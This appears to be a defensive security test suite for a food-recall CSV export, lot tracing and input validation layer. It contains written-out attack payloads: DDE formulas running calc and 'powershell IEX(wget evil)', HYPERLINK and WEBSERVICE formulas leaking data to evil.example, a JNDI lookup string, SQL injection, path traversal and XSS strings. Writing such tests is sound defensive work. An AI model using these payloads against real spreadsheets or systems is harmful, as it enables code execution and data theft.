// Red team: attacks on the domain layer (CSV export, lot tracing, input limits).
// Each case feeds one hostile input and checks the safe behaviour the code really has.
import test from 'node:test';
import assert from 'node:assert/strict';
import { COLUMNS, HOLDER_COLUMNS, csvField, csvRow, ftlCategory, recallPack, toCsv } from '../src/domain/recall.js';
import { lotKey, lotsByStore, suspectLots, traceLot } from '../src/domain/trace.js';
import { NOTE_LENGTH, checkBatch, checkText, isBatch } from '../src/domain/limits.js';
import { WINDOW_MS } from '../src/domain/incidents.js';
import { sampleStock, sampleStores } from '../src/data/sample.js';

/** Minimal RFC 4180 reader, so tests check what a spreadsheet would see. */
function parseCsv(text) {
  const rows = [];
  let row = [];
  let field = '';
  let quoted = false;
  for (let i = 0; i < text.length; i++) {
    const c = text[i];
    if (quoted) {
      if (c === '"' && text[i + 1] === '"') { field += '"'; i++; }
      else if (c === '"') quoted = false;
      else field += c;
    } else if (c === '"') quoted = true;
    else if (c === ',') { row.push(field); field = ''; }
    else if (c === '\r' && text[i + 1] === '\n') { row.push(field); rows.push(row); row = []; field = ''; i++; }
    else field += c;
  }
  row.push(field);
  rows.push(row);
  return rows;
}

const pristine = () => {
  assert.equal(({}).polluted, undefined, 'Object.prototype was polluted');
  assert.equal(Object.prototype.polluted, undefined);
  assert.equal(typeof Object.prototype.toString, 'function');
};

// ------------------------------------------------ CSV formula injection (CWE-1236)

const FORMULAS = [
  '=1+1',
  '=SUM(A1:A9)',
  "=cmd|' /C calc'!A0",
  "=cmd|'/C powershell IEX(wget evil)'!A0",
  '=HYPERLINK("http://evil.example/?x="&A1,"Click")',
  '=IMPORTXML("http://evil.example","//a")',
  '=WEBSERVICE("http://evil.example")',
  '+1+1',
  "+cmd|' /C calc'!A0",
  '-1+1',
  "-2+3+cmd|' /C calc'!A0",
  '@SUM(1+1)',
  "@cmd|' /C calc'!A0",
  '\t=1+1',
  '\r=1+1',
  '=DDE("cmd";"/C calc";"!A0")',
  '=1+1;=2+2',
  '=\'"quoted"\'',
  '==1',
  '=',
  '+',
  '-',
  '@',
  '\t',
  '\r',
  '-BE-203',
  '=A1&"\r\n"&B1',
  '@"HYPERLINK"',
];

for (const payload of FORMULAS) {
  test(`csvField defuses formula ${JSON.stringify(payload)} with a leading apostrophe`, () => {
    const [[cell]] = parseCsv(csvField(payload));
    assert.equal(cell, `'${payload}`);
    assert.equal(cell[0], "'");
  });
}

const PLAIN = ['BE-203', 'Lincoln Park', '41.9, -87.6', '12/22/2026', '0', '25', 'Shipping', 'a=b', 'x+y', 'note @ desk'];
for (const value of PLAIN) {
  test(`csvField keeps the harmless value ${JSON.stringify(value)} exact`, () => {
    assert.deepEqual(parseCsv(csvField(value)), [[value]]);
  });
}

const BREAKERS = [
  'a"b',
  '"',
  '""',
  '","',
  'a,b,c',
  'line1\r\nline2',
  'line1\nline2',
  'line1\rline2',
  '"\r\n"injected","row"\r\n"',
  ',,,,,,,,,,,,,,,,',
  'x\r\n=1+1',
  '\u2028\u2029',
];
for (const value of BREAKERS) {
  test(`a row with ${JSON.stringify(value)} stays one row with the same field count`, () => {
    const row = ['a', value, 'c'];
    const rows = parseCsv(toCsv(['A', 'B', 'C'], [row, row]));
    assert.equal(rows.length, 3);
    for (const r of rows) assert.equal(r.length, 3);
    assert.equal(rows[1][1], value);
  });
}

test('csvField turns null and undefined into empty quoted fields', () => {
  assert.equal(csvField(null), '""');
  assert.equal(csvField(undefined), '""');
});

test('csvField stringifies objects instead of running them', () => {
  const evil = { toString: () => '=1+1' };
  assert.deepEqual(parseCsv(csvField(evil)), [["'=1+1"]]);
});

test('csvRow quotes every field so commas never shift columns', () => {
  assert.equal(csvRow(['a,b', 'c']), '"a,b","c"');
});

// recallPack with hostile store names, areas and chain names.

const transfer = (id, donorId, storeId, batch, over = {}) => ({
  id, issueKey: `SIG-${id}`, kind: 'stock', donorId, storeId, itemKey: 'beef', quantity: 6,
  batches: [batch], status: 'RECEIVED', history: [{ status: 'RECEIVED', at: 1_700_000_000_000 }], ...over,
});

const HOSTILE_NAMES = [
  "=cmd|' /C calc'!A0",
  '=HYPERLINK("http://evil.example","x")',
  '+SUM(1)',
  '-1+1',
  '@SUM(1)',
  '\t=1',
  '\r=1',
  'Store "One"\r\nSecond,Row',
];

for (const name of HOSTILE_NAMES) {
  test(`recallPack defuses store name ${JSON.stringify(name)} in both CSV files`, () => {
    const stores = [
      { id: 'a', name, area: name, lat: 41.9, lon: -87.6 },
      { id: 'b', name: 'Safe', area: 'Safe', lat: 41.8, lon: -87.7 },
    ];
    const stock = [
      { storeId: 'a', items: { beef: { quantity: 4, batch: 'BE-203' } } },
      { storeId: 'b', items: { beef: { quantity: 2, batch: 'BE-203' } } },
    ];
    const pack = recallPack({ itemKey: 'beef', batch: 'BE-203', stock, requests: [transfer(1, 'b', 'a', 'BE-203')], stores });
    const events = parseCsv(pack.csv);
    const holders = parseCsv(pack.holdersCsv);
    assert.equal(events.length, 1 + pack.rows.length);
    assert.equal(holders.length, 1 + pack.holders.length);
    for (const r of events) assert.equal(r.length, COLUMNS.length);
    for (const r of holders) assert.equal(r.length, HOLDER_COLUMNS.length);
    for (const cell of [...events.flat(), ...holders.flat()]) assert.doesNotMatch(cell, /^[=+\-@\t\r]/);
  });
}

for (const chain of ['=1+1', '@x', '+x', '-x']) {
  test(`recallPack defuses chain name ${JSON.stringify(chain)} only when it leads the cell`, () => {
    const stores = [{ id: 'a', name: 'A' }, { id: 'b', name: 'B' }];
    const stock = [{ storeId: 'a', items: { beef: { quantity: 1, batch: 'BE-1' } } }];
    const pack = recallPack({ itemKey: 'beef', batch: 'BE-1', stock, requests: [transfer(2, 'b', 'a', 'BE-1')], stores, chain });
    for (const cell of parseCsv(pack.csv).flat()) assert.doesNotMatch(cell, /^[=+\-@\t\r]/);
  });
}

test('recallPack defuses a hostile batch code in every cell', () => {
  const batch = "=cmd|' /C calc'!A0";
  const stock = [{ storeId: 'a', items: { beef: { quantity: 1, batch } } }];
  const pack = recallPack({ itemKey: 'beef', batch, stock, requests: [transfer(3, 'b', 'a', batch)], stores: [] });
  const cells = parseCsv(pack.csv).flat();
  assert.ok(cells.includes(`'${batch}`));
  for (const cell of cells) assert.doesNotMatch(cell, /^[=+\-@\t\r]/);
});

test('recallPack defuses a hostile transfer key', () => {
  const stock = [{ storeId: 'a', items: { beef: { quantity: 1, batch: 'BE-9' } } }];
  const pack = recallPack({ itemKey: 'beef', batch: 'BE-9', stock, requests: [transfer(4, 'b', 'a', 'BE-9', { issueKey: '=HYPERLINK("x")' })] });
  assert.ok(parseCsv(pack.csv).flat().includes('\'=HYPERLINK("x")'));
});

test('recallPack defuses a hostile store id when the store is unknown', () => {
  const stock = [{ storeId: '@evil', items: { beef: { quantity: 1, batch: 'BE-8' } } }];
  const pack = recallPack({ itemKey: 'beef', batch: 'BE-8', stock, requests: [] });
  assert.ok(parseCsv(pack.holdersCsv).flat().includes("'@evil"));
  assert.ok(pack.gaps.some((g) => /no location description/.test(g)));
});

test('recallPack refuses non-finite coordinates instead of printing them', () => {
  const stores = [{ id: 'a', name: 'A', lat: Infinity, lon: NaN }];
  const stock = [{ storeId: 'a', items: { beef: { quantity: 1, batch: 'BE-7' } } }];
  const pack = recallPack({ itemKey: 'beef', batch: 'BE-7', stock, stores });
  assert.equal(pack.holders[0][2], '');
});

test('recallPack refuses coordinates given as strings', () => {
  const stores = [{ id: 'a', name: 'A', lat: '=1', lon: '=2' }];
  const stock = [{ storeId: 'a', items: { beef: { quantity: 1, batch: 'BE-6' } } }];
  assert.equal(recallPack({ itemKey: 'beef', batch: 'BE-6', stock, stores }).holders[0][2], '');
});

// ------------------------------------------------ prototype pollution and special keys

const SPECIAL = ['__proto__', 'constructor', 'prototype', 'toString', 'hasOwnProperty', 'valueOf', '__defineGetter__', 'isPrototypeOf'];

/** Builds an object with an own key, even for __proto__, as JSON.parse would. */
const own = (key, value) => Object.defineProperty({}, key, { value, enumerable: true, writable: true, configurable: true });

for (const key of SPECIAL) {
  test(`lotsByStore treats "${key}" as a plain store id`, () => {
    const map = lotsByStore([{ storeId: key, items: { beef: { quantity: 1, batch: 'BE-1' } } }]);
    assert.ok(map.get(key).has('beef|BE-1'));
    pristine();
  });

  test(`lotsByStore treats "${key}" as a plain item key`, () => {
    const map = lotsByStore([{ storeId: 's', items: own(key, { quantity: 1, batch: 'BE-1', polluted: 'yes' }) }]);
    assert.ok(map.get('s').has(`${key}|BE-1`));
    pristine();
  });

  test(`lotsByStore treats "${key}" as a plain batch code`, () => {
    const map = lotsByStore([{ storeId: 's', items: { beef: { quantity: 1, batch: key } } }]);
    assert.deepEqual([...map.get('s').keys()], [`beef|${key}`]);
    pristine();
  });

  test(`traceLot with item "${key}" and batch "${key}" finds nothing and pollutes nothing`, () => {
    const stock = [{ storeId: 's', items: { beef: { quantity: 1, batch: 'BE-1' } } }];
    const r = traceLot({ itemKey: key, batch: key, stock, requests: [] });
    assert.deepEqual(r.stores, []);
    assert.deepEqual(r.moves, []);
    pristine();
  });

  test(`recallPack for item "${key}" is a plain pack with no FTL claim`, () => {
    const stock = [{ storeId: 's', items: { beef: { quantity: 1, batch: 'BE-1' } } }];
    const pack = recallPack({ itemKey: key, batch: 'BE-1', stock, requests: [transfer(9, 'x', 's', 'BE-1', { itemKey: key })] });
    assert.equal(pack.onFoodTraceabilityList, false);
    assert.equal(pack.ftl, 'Not on FTL');
    assert.equal(pack.product, key);
    assert.ok(pack.holders.every((h) => (typeof h[5] === 'number' || typeof h[5] === 'string') && !/function|\[object/.test(String(h[5]))));
    pristine();
  });

  test(`ftlCategory("${key}") is never an inherited value`, () => {
    assert.equal(ftlCategory(key), 'Not on FTL');
  });
}

test('a JSON stock record with an own __proto__ item cannot pollute through lotsByStore', () => {
  const stock = JSON.parse('[{"storeId":"s","items":{"__proto__":{"quantity":1,"batch":"BE-1","polluted":"yes"}}}]');
  const map = lotsByStore(stock);
  assert.ok(map.get('s').has('__proto__|BE-1'));
  pristine();
});

test('a JSON transfer with __proto__ fields cannot pollute through traceLot', () => {
  const requests = JSON.parse('[{"id":"1","status":"RECEIVED","storeId":"__proto__","donorId":"constructor","itemKey":"beef","batches":["BE-1"],"__proto__":{"polluted":"yes"}}]');
  const r = traceLot({ itemKey: 'beef', batch: 'BE-1', stock: [], requests });
  assert.deepEqual(r.stores, ['__proto__']);
  assert.equal(r.moves[0].to, '__proto__');
  pristine();
});

test('suspectLots accepts __proto__ and constructor as reporting stores without pollution', () => {
  const now = 10 * WINDOW_MS;
  const stock = [
    { storeId: '__proto__', items: { beef: { quantity: 1, batch: 'BE-1' } } },
    { storeId: 'constructor', items: { beef: { quantity: 1, batch: 'BE-1' } } },
  ];
  const reports = ['__proto__', 'constructor'].map((storeId, i) => ({
    id: `r${i}`, storeId, category: 'food-safety', status: 'OPEN', createdAt: now - 1, itemKey: '__proto__', batch: 'toString',
  }));
  const r = suspectLots({ reports, stock, now });
  assert.equal(r.suspects[0].lot, 'beef|BE-1');
  assert.deepEqual(r.suspects[0].explains.sort(), ['__proto__', 'constructor']);
  pristine();
});

test('a store record without items is skipped, not a crash', () => {
  assert.equal(lotsByStore([{ storeId: 's' }, { storeId: 't', items: null }]).size, 0);
});

test('a transfer that was never received does not count as a move, whatever it claims', () => {
  const r = traceLot({ itemKey: 'beef', batch: 'BE-1', stock: [], requests: [transfer(5, 'a', 'b', 'BE-1', { status: 'OPEN', history: [{ status: 'RECEIVED', at: 1 }] })] });
  assert.deepEqual(r.moves, []);
});

// ------------------------------------------------ resource exhaustion

const STORES = sampleStores();
const STOCK = sampleStock(STORES);
const NOW = 10 * WINDOW_MS;
const ITEMS = Object.keys(STOCK[0].items);

/** Every one of the 120 stores reports a problem with every item. */
const FLOOD = Array.from({ length: 2000 }, (_, i) => ({
  id: `r${i}`, storeId: STORES[i % STORES.length].id, createdAt: NOW - 1000 - i,
  category: 'food-safety', itemKey: ITEMS[i % ITEMS.length], batch: `B-${i % 7}`, status: 'OPEN',
}));

for (const limit of [0, 1, 5, 20, 100]) {
  test(`suspectLots over 120 stores and 2,000 reports finishes in 2 s and keeps limit ${limit}`, () => {
    const start = performance.now();
    const r = suspectLots({ reports: FLOOD, stock: STOCK, now: NOW, limit });
    assert.ok(performance.now() - start < 2000, 'too slow');
    assert.equal(r.reportingStores.length, 120);
    assert.ok(r.suspects.length <= limit);
  });
}

test('suspectLots ignores 2,000 stale reports outside the window', () => {
  const stale = FLOOD.map((r) => ({ ...r, createdAt: NOW - WINDOW_MS - 1 }));
  assert.deepEqual(suspectLots({ reports: stale, stock: STOCK, now: NOW }).suspects, []);
});

test('suspectLots ignores 2,000 closed or non-safety reports', () => {
  const noise = FLOOD.map((r, i) => (i % 2 ? { ...r, status: 'RESOLVED' } : { ...r, category: 'equipment' }));
  assert.deepEqual(suspectLots({ reports: noise, stock: STOCK, now: NOW }).suspects, []);
});

test('suspectLots with 5,000 received transfers still finishes in 2 s', () => {
  const requests = Array.from({ length: 5000 }, (_, i) =>
    transfer(i, STORES[i % 120].id, STORES[(i + 1) % 120].id, `BE-${i % 50}`));
  const start = performance.now();
  suspectLots({ reports: FLOOD, stock: STOCK, requests, now: NOW });
  assert.ok(performance.now() - start < 2000);
});

const HUGE = 'A'.repeat(1_000_000);

test('a 1 MB batch code is traced as one lot without crashing', () => {
  const stock = [{ storeId: 's', items: { beef: { quantity: 1, batch: HUGE } } }];
  assert.deepEqual(traceLot({ itemKey: 'beef', batch: HUGE, stock }).stores, ['s']);
});

test('a 1 MB batch code is refused by checkBatch in under 50 ms', () => {
  const start = performance.now();
  assert.throws(() => checkBatch(HUGE), { code: 'INVALID' });
  assert.ok(performance.now() - start < 50);
});

test('a 1 MB note is refused by checkText in under 50 ms', () => {
  const start = performance.now();
  assert.throws(() => checkText(HUGE, 'note'), { code: 'INVALID' });
  assert.ok(performance.now() - start < 50);
});

test('a near-miss batch that would trouble a backtracking regex is refused fast', () => {
  const start = performance.now();
  assert.equal(isBatch(`${'A '.repeat(50_000)}!`), false);
  assert.ok(performance.now() - start < 50);
});

test('csvField quotes a 1 MB value of quotes in under 500 ms and keeps one field', () => {
  const start = performance.now();
  const rows = parseCsv(csvField('"'.repeat(1_000_000)));
  assert.ok(performance.now() - start < 500);
  assert.equal(rows.length, 1);
  assert.equal(rows[0][0].length, 1_000_000);
});

test('lotKey is stable for keys with separators the batch rules forbid', () => {
  assert.equal(lotKey('beef', 'BE-1'), 'beef|BE-1');
  assert.equal(isBatch('BE|1'), false);
});

// ------------------------------------------------ input validation: batch codes

const BAD_BATCHES = [
  "BE-203' OR 1=1",
  "BE-203' OR '1'='1",
  '"; DROP TABLE stock;--',
  'BE-203; DELETE',
  'BE-203" OR batch != "',
  'batch = "x" OR project = SIG',
  '../../etc/passwd',
  '..\\..\\windows',
  '/etc/passwd',
  'BE\u0000203',
  'BE-203\u0000',
  '\u0000',
  'BE\n203',
  'BE\r203',
  'BE\t203',
  'BE\u0007203',
  'ВЕ-203', // Cyrillic Ve and Ie
  'ΒΕ-203', // Greek Beta and Epsilon
  'BE‐203', // Unicode hyphen
  'BE－203', // full-width hyphen
  '１２３',
  'BE-203\u200B',
  'BE\u202E302',
  '<script>alert(1)</script>',
  '${jndi:ldap://evil.example/a}',
  '{{7*7}}',
  '%27%20OR%201%3D1',
  'BE_203',
  'BE|203',
  'BE*',
  'BE?',
  'BE~203',
  '-BE-203',
  '.BE',
  '#1',
  ' ',
  'A'.repeat(41),
  `B${'E'.repeat(40)}`,
];

for (const value of BAD_BATCHES) {
  test(`checkBatch refuses ${JSON.stringify(value.length > 30 ? `${value.slice(0, 12)}...(${value.length})` : value)}`, () => {
    if (value === ' ') {
      assert.equal(checkBatch(value), null);
      return;
    }
    assert.throws(() => checkBatch(value), { code: 'INVALID', message: /batch number/ });
  });
}

const GOOD_BATCHES = [
  ['BE-203', 'BE-203'],
  ['be-203', 'BE-203'],
  ['  be-203  ', 'BE-203'],
  ['\uFEFFBE-203', 'BE-203'],
  ['BE-203\n', 'BE-203'],
  ['LOT 7/22', 'LOT 7/22'],
  ['A.B#1', 'A.B#1'],
  ['A'.repeat(40), 'A'.repeat(40)],
];
for (const [input, output] of GOOD_BATCHES) {
  test(`checkBatch accepts ${JSON.stringify(input.slice(0, 20))} as ${JSON.stringify(output.slice(0, 20))}`, () => {
    assert.equal(checkBatch(input), output);
  });
}

for (const value of [null, undefined, '', '   ', '\t\n']) {
  test(`checkBatch turns empty input ${JSON.stringify(value)} into null`, () => {
    assert.equal(checkBatch(value), null);
  });
}

test('every batch checkBatch accepts from 5,000 random inputs is printable ASCII', () => {
  let seed = 7;
  const rand = () => (seed = (seed * 1103515245 + 12345) % 2147483648) / 2147483648;
  const pool = 'Aa0 -./#|\'";\u0000\u200B\u0131\u017F\uFB00\u00DFВ%$\n\t\u202E';
  for (let i = 0; i < 5000; i++) {
    const length = 1 + Math.floor(rand() * 12);
    const input = Array.from({ length }, () => pool[Math.floor(rand() * pool.length)]).join('');
    let out;
    try { out = checkBatch(input); } catch (error) { assert.equal(error.code, 'INVALID'); continue; }
    if (out !== null) assert.match(out, /^[A-Z0-9][A-Z0-9 ./#-]{0,39}$/, JSON.stringify(input));
  }
});

// ------------------------------------------------ input validation: free text

test(`checkText refuses ${NOTE_LENGTH + 1} characters instead of cutting`, () => {
  assert.throws(() => checkText('a'.repeat(NOTE_LENGTH + 1), 'note'), { code: 'INVALID', message: /too long/ });
});

test(`checkText accepts exactly ${NOTE_LENGTH} characters`, () => {
  assert.equal(checkText('a'.repeat(NOTE_LENGTH), 'note').length, NOTE_LENGTH);
});

test('checkText honours a smaller limit', () => {
  assert.throws(() => checkText('abcdef', 'name', 5), { code: 'INVALID' });
});

test('checkText measures length after trimming padding', () => {
  assert.equal(checkText(`${' '.repeat(5000)}ok${' '.repeat(5000)}`, 'note'), 'ok');
});

for (const value of [null, undefined, '', '   ', '\n\t\r', '\uFEFF', '\u00A0\u2003']) {
  test(`checkText turns blank ${JSON.stringify(value)} into null`, () => {
    assert.equal(checkText(value, 'note'), null);
  });
}

test('checkText stringifies objects, it never evaluates them', () => {
  assert.equal(checkText({ toString: () => '=1+1' }, 'note'), '=1+1');
});

test('checkText counts astral characters by UTF-16 length, so emoji cannot dodge the limit', () => {
  assert.throws(() => checkText('\u{1F600}'.repeat(NOTE_LENGTH / 2 + 1), 'note'), { code: 'INVALID' });
});
